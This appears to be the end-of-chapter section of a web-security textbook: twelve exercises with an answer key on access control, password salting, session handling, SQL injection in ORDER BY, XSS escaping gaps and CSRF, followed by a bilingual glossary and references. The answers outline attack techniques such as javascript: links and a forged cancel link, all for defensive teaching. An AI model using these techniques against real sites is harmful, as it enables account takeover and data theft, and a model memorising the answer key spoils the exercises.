1. A page shows the button "Delete all" only to Ana. A visitor finds the address `/delete-all` in an old mail. What decides whether this is a problem?
2. Two accounts in a stolen file have the same hash. What do you know about the program, and what about the two people?
3. A thief can try 5 passwords per second for each stolen line, and there are 1,000 lines. How long does it take to try the 10,000 most frequent passwords against all lines? And if there were no salt?
4. Why may `slotd` use a fast hash for the keys on the cards, while a shop may not do it for the passwords of its customers?
5. A program makes the number of a session from the time and the name: `sha256("lou" + "1790000000")`. The result has 64 letters. Is it safe?
6. Somebody logs out, and the cookie disappears. Ten minutes later, a request with the old number works. Where is the mistake, and who can use it?
7. In which order do you check: "is this booking there?", "is somebody logged in?", "does it belong to this group?", "does the form come from us?" What does each visitor learn from the answers?
8. A search uses parameters for the text. But the user may also choose the column for sorting, and the program writes `ORDER BY {column}`. A `?` does not work at this place. What do you do?
9. A program translates `<`, `>`, `&`, and both quotes in all texts. Name a place in a page where this is not enough.
10. `SameSite=Lax` is set, and `/cancel` works with `GET`, too. What does an attacker do?
11. An agent has added the page `/export`, with which a group can download its bookings: `/export?name=Lou`. All tests pass. What do you look at first, and what does the new row in the table look like?
12. Why is "we have XSS under control, because our cookie is `HttpOnly`" wrong?

<details><summary>Answers</summary>

1. Only the check in the server at `/delete-all`. Whether a button is shown is politeness. If the server asks "is this Ana?", the old mail is harmless.

2. The program uses no salt. The two people have the same password, with great probability a frequent one, so a thief begins with it.

3. For one line, 10,000 / 5 = 2,000 seconds. For 1,000 lines, 2,000,000 seconds, or about 23 days. Without a salt, one calculates each password only once and compares it with all lines: 2,000 seconds, a little more than half an hour.

4. The keys are random and have 100 bits, so trying is hopeless at any speed. Passwords of people come from a list of a few million, and only the slowness of each attempt protects them.

5. No. The length says nothing. Whoever knows the name and guesses the time within an hour has only 3,600 numbers to try. What counts is how much of it nobody can know.

6. The session was deleted only in the browser. Everybody who has a copy of the number can go on using it, for example somebody at a shared computer, or somebody who has read a log.

7. First: is somebody logged in? Then: does the form come from us? Then the booking, and "not there" and "not yours" get the same answer. A stranger learns only that a login is needed. A group learns only about its own bookings.

8. A list of the good: a table in the program with the allowed words, for example `{"day": "day", "room": "room"}`, and an error for everything else. The text of the user is only used to choose from it, and never gets into the command.

9. In `href`, with an address that begins with `javascript:`. Also inside a script, and in an attribute without quotes, where a space is enough to end it.

10. They send Lou a link, or make a page that sends every visitor on to this address. With `Lax`, the browser adds the cookie if somebody follows a normal link. So a link to `/cancel?number=17` cancels.

11. Where the name comes from. Here it comes from the address, so every group can read the bookings of all others. It must come from the session, and the field must go. The row: somebody without a login: no. A group, own bookings: yes. A group, other bookings: no, and there is no way to ask for them.

12. The script does not need the cookie. It runs in Lou's browser, on our page, and can press every button there. The browser adds the cookie by itself.

If you missed question 2, 3, 4, or 5, reread Sections 30.1 and 30.2. For 1, 7, or 11, reread 30.3. For 8, 9, or 12, reread 30.4, and for 10, 30.5.
</details>

## Key terms

| term | 中文 | term | 中文 |
|---|---|---|---|
| authentication | 身分驗證 | authorization | 授權 |
| salt | 鹽值 | credential stuffing | 撞庫攻擊 |
| passkey | 通行密鑰 | cookie | Cookie |
| session | 工作階段 | session fixation | 工作階段固定攻擊 |
| broken access control | 存取控制失效 | SQL injection | SQL 注入 |
| cross-site scripting (XSS) | 跨站腳本攻擊 | cross-site request forgery (CSRF) | 跨站請求偽造 |
| same-origin policy | 同源政策 | content security policy | 內容安全政策 |

## References

1. OWASP, ["Password storage cheat sheet"](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html), read December 25, 2026.
2. Information Commissioner's Office, ["Penalty notice: 23andMe, Inc."](https://cy.ico.org.uk/media2/kclbljpo/23andme-penalty-notice.pdf), June 5, 2025.
3. NIST, ["Digital identity guidelines: authentication and authenticator management"](https://pages.nist.gov/800-63-4/sp800-63b.html), SP 800-63B-4, 2025.
4. W3C, ["Web authentication: an API for accessing public key credentials, level 3"](https://www.w3.org/TR/webauthn-3/), read December 25, 2026.
5. FIDO Alliance, ["Passkey index October 2026"](https://fidoalliance.org/wp-content/uploads/2026/10/Passkey-Index-October-2026.pdf), 2026.
6. B. Krebs, ["First American Financial Corp. leaked hundreds of millions of title insurance records"](https://krebsonsecurity.com/2019/05/first-american-financial-corp-leaked-hundreds-of-millions-of-title-insurance-records/), May 24, 2019.
7. OWASP, ["Top 10:2025"](https://owasp.org/Top10/2025/), 2025.
8. CISA and FBI, ["CL0P ransomware gang exploits CVE-2023-34362 MOVEit vulnerability"](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-158a), June 7, 2023.
9. S. Kamkar, ["The MySpace worm"](https://samy.pl/myspace/), with a [technical explanation](https://samy.pl/myspace/tech.html), 2005.
10. L. Weichselbaum and others, ["CSP is dead, long live CSP!"](https://research.google/pubs/csp-is-dead-long-live-csp-on-the-insecurity-of-whitelists-and-the-future-of-content-security-policy/), CCS 2016.
11. F. Valsorda, ["Cross-site request forgery"](https://words.filippo.io/csrf/), August 13, 2025.
12. J. E. Dunn, ["Output from vibe coding tools prone to critical security flaws, study finds"](https://www.infoworld.com/article/4116937/output-from-vibe-coding-tools-prone-to-critical-security-flaws-study-finds-2.html), *InfoWorld*, January 14, 2026.
